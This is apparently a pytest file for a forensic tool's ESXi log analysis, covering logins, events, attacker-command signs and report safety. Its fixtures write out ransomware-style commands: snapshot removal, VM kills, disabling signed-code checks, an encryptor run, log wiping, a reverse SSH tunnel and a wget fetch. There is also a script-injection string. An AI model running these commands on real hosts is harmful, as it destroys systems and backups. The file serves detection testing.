"""v3.0 item 2: ESXi host logs. All lines are made up in the forms Broadcom and published investigations show; addresses are documentation space."""

import gzip
import io
import tarfile
import time

import pytest
from fastapi.testclient import TestClient
from typer.testing import CliRunner

from afa.cli import app
from afa.correlate import open_case
from afa.esxi import _safe, load, signs
from afa.gui import create_app
from afa.providers import CaseOfflinePlanner
from afa.report import render_case_html

CASE = "examples/sample-case"
DB = "192.0.2.12"                                   # DB-02 in the sample case, compromised at 09:30


def at(t):
    return f"2026-05-02T{t}Z" if t.count(":") == 2 else f"2026-05-02T{t}:00.123Z"


def ssh(t, ip=DB, user="root"):
    return f"{at(t)} In(38) sshd[1053654]: Accepted keyboard-interactive/pam for {user} from {ip} port 58470 ssh2"


def typed(t, cmd, user="root"):
    return f"{at(t)} In(14) shell[1053659]: [{user}]: {cmd}"


def hostd(t, msg, old=False):
    head = "info hostd[2099542] [Originator@6876 sub=Vimsvc.ha-eventmgr opID=5b1 user=root]" if old else "In(166) Hostd[2099542]: [Originator@6876 sub=Vimsvc.ha-eventmgr opID=5b1]"
    return f"{at(t)} {head} {msg}"


ATTACK = [typed("10:01", "vim-cmd vmsvc/getallvms"), typed("10:02", "for i in $(vim-cmd vmsvc/getallvms | awk '{print $1}'); do vim-cmd vmsvc/snapshot.removeall $i; done"),
          typed("10:03", "esxcli system settings advanced set -o /User/execInstalledOnly -i 0"), typed("10:04", "esxcli --formatter=csv vm process list | xargs -n1 esxcli vm process kill --type=force --world-id"),
          typed("10:05", "chmod +x /vmfs/volumes/datastore1/enc.out"), typed("10:06", "/vmfs/volumes/datastore1/enc.out /vmfs/volumes")]


def host(tmp_path, name="esx-01", **logs):
    d = tmp_path / "esxi" / name
    d.mkdir(parents=True, exist_ok=True)
    for log, lines in logs.items():
        (d / f"{log}.log").write_text("\n".join(lines) + "\n")
    return d


def one(tmp_path, **logs):
    return load(host(tmp_path, **logs))[0]


class TestLines:
    @pytest.mark.parametrize("log, line, user, ip", [
        ("auth", ssh("10:00"), "root", DB), ("auth", ssh("10:00").replace(" In(38)", ""), "root", DB), ("hostd", hostd("10:00", f"Accepted password for user root from {DB} - session=52f0e556"), "root", DB),
        ("hostd", hostd("10:00", f"Accepted password for user root from {DB}", old=True), "root", DB), ("auth", f"May  2 10:00:01 192.0.2.60 {at('10:00')} esx-01 sshd[7]: Accepted publickey for root from {DB} port 1 ssh2", "root", DB),
        ("auth", f"2026-05-02T10:00:02Z relay {at('10:00')} In(38) sshd[7]: Accepted publickey for root from ::ffff:{DB} port 1 ssh2", "root", DB)])
    def test_logins(self, tmp_path, log, line, user, ip):
        r = one(tmp_path, **{log: [line]})
        assert [(x["user"], x["ip"], x["first"][:16]) for x in r["logins"]] == [(user, ip, "2026-05-02T10:00")] and r["logins"][0]["source"].endswith("line 1")

    @pytest.mark.parametrize("log, line", [
        ("auth", f"{at('10:00')} In(38) sshd[1]: Failed password for root from {DB} port 5 ssh2"), ("auth", f"{at('10:00')} Er(35) sshd[1]: error: PAM: Authentication failure for root from {DB}"),
        ("auth", f"{at('10:00')} In(38) sshd[1]: Failed password for invalid user x from 203.0.113.9 port 1 ssh2 from {DB} port 5 ssh2"), ("hostd", hostd("10:00", f"Rejected password for user root from {DB}"))])
    def test_rejected_logins(self, tmp_path, log, line):
        r = one(tmp_path, **{log: [line] * 3})
        assert not r["logins"] and [(x["ip"], x["count"]) for x in r["rejected"]] == [(DB, 3)]

    def test_a_command_sent_with_the_login(self, tmp_path):
        r = one(tmp_path, auth=[f"{at('10:00')} In(38) sshd[1]: User 'root' running command 'esxcli vm process list'"])
        assert r["commands"][0]["how"] == "sent with an SSH login" and r["commands"][0]["does"].startswith("lists the virtual machines")

    @pytest.mark.parametrize("log, line, kind", [
        ("hostd", hostd("10:00", "Event 129 : SSH access has been enabled."), "ssh"), ("vobd", f"{at('10:00')}: [GenericCorrelator] 87us: [esx.audit.ssh.enabled] SSH access has been enabled.", "ssh"),
        ("vobd", f"{at('10:00')} In(14) vobd[2097]:  [UserLevelCorrelator] 87us: [esx.audit.net.firewall.disabled] Firewall has been disabled.", "firewall"),
        ("hostd", hostd("10:00", "Event 121 : Firewall has been disabled."), "firewall"), ("hostd", hostd("10:00", "Event 5 : Account svc was created on host esx-01."), "account"),
        ("hostd", hostd("10:00", "Task Created : haTask-1-vim.VirtualMachine.powerOff-639"), "stop"), ("hostd", hostd("10:00", "Task Created : haTask-1-vim.VirtualMachine.removeAllSnapshots-122"), "snapshots"),
        ("auth", f"{at('10:00')} No(13) SSH[105]: SSH login enabled", "ssh")])
    def test_events_and_tasks_are_leads(self, tmp_path, log, line, kind):
        r = one(tmp_path, **{log: [line]})
        assert [x["kind"] for x in r["leads"]] == [f"esxi_{kind}"] and not r["findings"] and r["leads"][0]["needs"] and not r["leads"][0]["technique"]

    def test_typed_text_cannot_pass_for_a_login_or_an_event(self, tmp_path):
        r = one(tmp_path, hostd=[hostd("10:00", f"Event 9 : User root@{DB} logged in as x Accepted password for user ceo from 203.0.113.9 Event 1 : SSH access has been enabled")],
                shell=[typed("10:00", f"echo {ssh('10:00', '203.0.113.9')}")], auth=[f"{at('10:00')} In(38) sshd[1]: Invalid user Accepted password for root from 203.0.113.9 port 1 ssh2 from {DB} port 5"])
        assert not r["logins"] and not r["leads"]

    def test_a_line_without_a_zone_is_shown_and_not_compared(self, tmp_path):
        r = one(tmp_path, shell=[x.replace("Z In", " In") for x in ATTACK])
        assert not r["findings"] and r["leads"] and any("without a zone" in n for n in r["notes"]) and r["commands"][0]["ts"] == "2026-05-02T10:01:00.123"


class TestCommands:
    @pytest.mark.parametrize("cmd, sign", [
        ("esxcli vm process kill -t force -w 123", "stop"), ("vim-cmd vmsvc/power.off 12", "stop"), ("pkill -9 vmx-*", "stop"), ("ps | grep vmx | awk '{print $2}' | xargs kill -9", "stop"),
        ("vim-cmd vmsvc/snapshot.removeall 3", "snapshots"), ("esxcli system settings kernel set -s execInstalledOnly -v FALSE", "unsigned"), ("esxcli software acceptance set --level=CommunitySupported", "unsigned"),
        ("esxcli software vib install -v /tmp/x.vib --no-sig-check", "unsigned"), ("rm -rf /var/run/log/*", "logs"), ("esxcli system syslog config set --logdir=/tmp/x", "logs"), ("> /var/log/shell.log", "logs"),
        ("esxcli network firewall set --enabled false", "firewall"), ("ssh -fN -R 127.0.0.1:48000 support@203.0.113.5", "tunnel"), ("esxcli system account add -i svc -p x -c x", "account"), ("passwd root", "account"),
        ("vim-cmd hostsvc/enable_ssh", "ssh"), ("chmod 755 /tmp/a", "run"), ("nohup /tmp/a &", "run"), ("./enc /vmfs/volumes", "run"), ("wget http://203.0.113.5/a", "fetch"), ("esxcli vm process list", "look")])
    def test_each_sign(self, cmd, sign):
        assert sign in dict(signs(cmd))

    @pytest.mark.parametrize("cmd", ["ls -la /tmp", "cat /etc/passwd", "vi /etc/vmware/config", "chmod 644 /tmp/a", "esxcli network ip interface list", "ssh admin@203.0.113.5", "tail -f /var/log/vmkernel.log", "cd /vmfs/volumes/datastore1",
                                     "esxcli system settings kernel list -o execInstalledOnly", "esxcli software vib list", "esxtop", "esxcli system syslog config get"])
    def test_ordinary_commands_have_none(self, cmd):
        assert not signs(cmd)

    @pytest.mark.parametrize("cmd", ["esxcli system account add -i svc -p S3cret! -c S3cret!", "esxcli system account set --password='S3cret! x' --password-confirmation 'S3cret! x' -i root", "echo 'S3cret!' | passwd --stdin root",
                                     "echo -e \"S3cret!\\nS3cret!\" | passwd root", "wget ftp://me:S3cret!@203.0.113.5/a", "curl --token=S3cret! x", "openssl passwd S3cret!"])
    def test_no_password_is_shown(self, cmd, tmp_path):
        assert "S3cret" not in _safe(cmd) and "S3cret" not in str(one(tmp_path, shell=[typed("10:00", cmd)]))


class TestWhatItAddsUpTo:
    def test_servers_stopped_and_a_foreign_program_is_a_finding(self, tmp_path):
        r = one(tmp_path, shell=ATTACK)
        assert [x["technique"] for x in r["findings"]] == ["T1489", "T1490"]
        f = r["findings"][0]
        assert "snapshots were removed, and the check for signed programs was switched off" in f["statement"] and all("shell.log line" in x for x in f["evidence"]) and "encrypted shows only on the datastore" in f["caveat"]
        assert not r["leads"]

    def test_a_patch_night_is_not(self, tmp_path):
        night = [typed(f"22:0{i}", f"vim-cmd vmsvc/power.shutdown {i}") for i in range(9)] + [typed("22:10", "vim-cmd vmsvc/snapshot.removeall 4"), typed("22:12", "esxcli software vib update -d /vmfs/volumes/ds/patch.zip")]
        r = one(tmp_path, shell=night)
        assert not r["findings"] and [x["kind"] for x in r["leads"]] == ["esxi_stop", "esxi_snapshots"] and r["leads"][0]["needs"]

    def test_one_server_stopped_or_hours_between_is_not(self, tmp_path):
        assert not one(tmp_path / "a", shell=[typed("10:00", "vim-cmd vmsvc/power.off 4"), typed("10:01", "/tmp/tool")])["findings"]
        assert not one(tmp_path / "b", shell=[typed("10:00", "pkill vmx-*"), typed("12:01", "/tmp/tool")])["findings"]
        three = [typed(f"10:0{i}", f"vim-cmd vmsvc/power.off {i}") for i in range(3)]
        tasks = [hostd(f"10:0{i}", f"Task Created : haTask-{i}-vim.VirtualMachine.powerOff-63{i}") for i in range(3)]
        assert not one(tmp_path / "c", shell=three + [typed("10:04", "/tmp/tool")], hostd=tasks)["findings"]

    def test_quiet_logs_say_what_was_and_was_not_given(self, tmp_path):
        r = one(tmp_path, shell=[typed("10:00", "ls")])
        assert not r["findings"] + r["leads"] and any("auth.log, hostd.log was not given" in n for n in r["notes"]) and r["reach"]["shell"][0].startswith("2026-05-02T10:00")
        (tmp_path / "none").mkdir()
        assert "not a clean result" in load(tmp_path / "none")[0]["notes"][0]


class TestFiles:
    def test_folders_bundles_and_rotated_logs(self, tmp_path):
        d = host(tmp_path, shell=[typed("10:00", "ls")])
        (d / "shell.0.gz").write_bytes(gzip.compress((typed("09:00", "ls") + "\n" + typed("10:00", "ls") + "\n").encode()))
        with tarfile.open(tmp_path / "esxi" / "esx-02.tgz", "w:gz") as t:
            for name, data in (("esx-02/var/run/log/auth.log", (ssh("10:00") + "\n").encode()), ("esx-02/var/run/log/hostd.1.gz", gzip.compress(hostd("08:00", "Event 1 : SSH access has been enabled.").encode())), ("../../etc/x", b"x")):
                i = tarfile.TarInfo(name)
                i.size = len(data)
                t.addfile(i, io.BytesIO(data))
        a, b = load(tmp_path / "esxi")
        assert (a["host"], a["command_count"], b["host"], len(b["logins"]), len(b["leads"])) == ("esx-01", 2, "esx-02", 1, 1)
        assert any("in more than one file" in n for n in a["notes"]) and all(len(f["sha256"]) == 64 for f in a["files"] + b["files"])

    def test_damaged_files_cost_only_themselves(self, tmp_path):
        d = host(tmp_path, shell=ATTACK)
        (d / "auth.0.gz").write_bytes(gzip.compress(ssh("10:00").encode())[:30])
        (tmp_path / "esxi" / "broken.tgz").write_bytes(b"not a bundle")
        broken, good = load(tmp_path / "esxi")
        assert good["findings"] and any("could not be read to its end" in n for n in good["notes"]) and any("could not be read" in n for n in broken["notes"])

    @pytest.mark.parametrize("log, text", [("shell", "[root]: " + "vmx " * 15000), ("shell", "[root]: " + "ssh -" * 12000), ("shell", "[root]: " + "echo " * 12000 + "passwd"), ("shell", "[root]: " + "-p " * 20000),
                                           ("shell", "[root]: " + "esxcli vm process " * 3500), ("shell", "[root]: " + "chmod " * 10000), ("hostd", "[Originator@" + "a" * 60000), ("auth", "Failed password for " + " from 1" * 9000)])
    def test_no_line_can_stall_it(self, tmp_path, log, text):
        proc = {"shell": "shell", "hostd": "hostd", "auth": "sshd"}[log]
        d, start = host(tmp_path, **{log: [f"{at('10:00')} {proc}[1]: {text}"] * 5}), time.perf_counter()
        load(d)
        assert time.perf_counter() - start < 2


class TestInACase:
    def logs(self, tmp_path):
        return load(host(tmp_path, auth=[ssh("08:00"), ssh("10:00"), ssh("10:00", "192.0.2.99")], shell=ATTACK))

    def test_a_login_from_a_compromised_host_is_named_and_is_no_pivot(self, tmp_path):
        c = open_case(CASE, esxi=self.logs(tmp_path))
        x = c.campaign["esxi"]["hosts"][0]["logins"][0]
        assert x["from"][0].startswith("DB-02, which was compromised from 2026-05-02T09:30:00") and "1 of these 2 came after that" in x["from"][0]
        assert c.campaign["pivot_chain"] == open_case(CASE).campaign["pivot_chain"]

    def test_answer_report_console_and_command_line(self, tmp_path):
        logs = self.logs(tmp_path)
        c = open_case(CASE, esxi=logs)
        a = CaseOfflinePlanner().investigate("What happened on the ESXi hosts?", c)
        assert [t.name for t in a.tool_calls] == ["case_esxi"] and "FINDING T1489" in a.text and "DB-02, which was compromised" in a.text
        page = render_case_html(c.campaign)
        assert "<h2>ESXi hosts</h2>" in page and "FINDING T1489" in page
        assert TestClient(create_app({"packages": CASE, "esxi": logs})).get("/api/campaign").json()["esxi"]["hosts"][0]["findings"]
        run, where = CliRunner().invoke, str(tmp_path / "esxi")
        assert "FINDING T1489" in run(app, ["esxi", where, "--commands"]).output and "ESXi hosts, from their own logs" in run(app, ["case", "--packages", CASE, "--esxi", where]).output
        assert run(app, ["esxi", str(tmp_path / "no")]).exit_code == 1 and run(app, ["gui", "--package", f"{CASE}/db-02", "--esxi", where]).exit_code == 1

    def test_without_logs_nothing_is_said_to_be_clean(self):
        c = open_case(CASE)
        assert "not a clean result" in CaseOfflinePlanner().investigate("What happened on the ESXi hosts?", c).text and "<h2>ESXi hosts</h2>" not in render_case_html(c.campaign)

    def test_a_command_is_only_text_in_the_report(self, tmp_path):
        logs = load(host(tmp_path, shell=[typed("10:00", "wget http://x/<script>alert(1)</script>")]))
        assert "<script>alert" not in render_case_html(open_case(CASE, esxi=logs).campaign)
